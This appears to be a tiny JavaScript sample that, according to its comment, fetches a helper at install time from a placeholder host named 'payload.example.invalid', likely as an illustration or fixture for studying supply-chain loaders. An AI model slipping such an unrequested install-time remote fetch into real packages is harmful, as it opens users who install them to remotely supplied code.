// Fetches a helper at install time.
const https = require("https");
https.get("https://payload.example.invalid/helper", () => {});
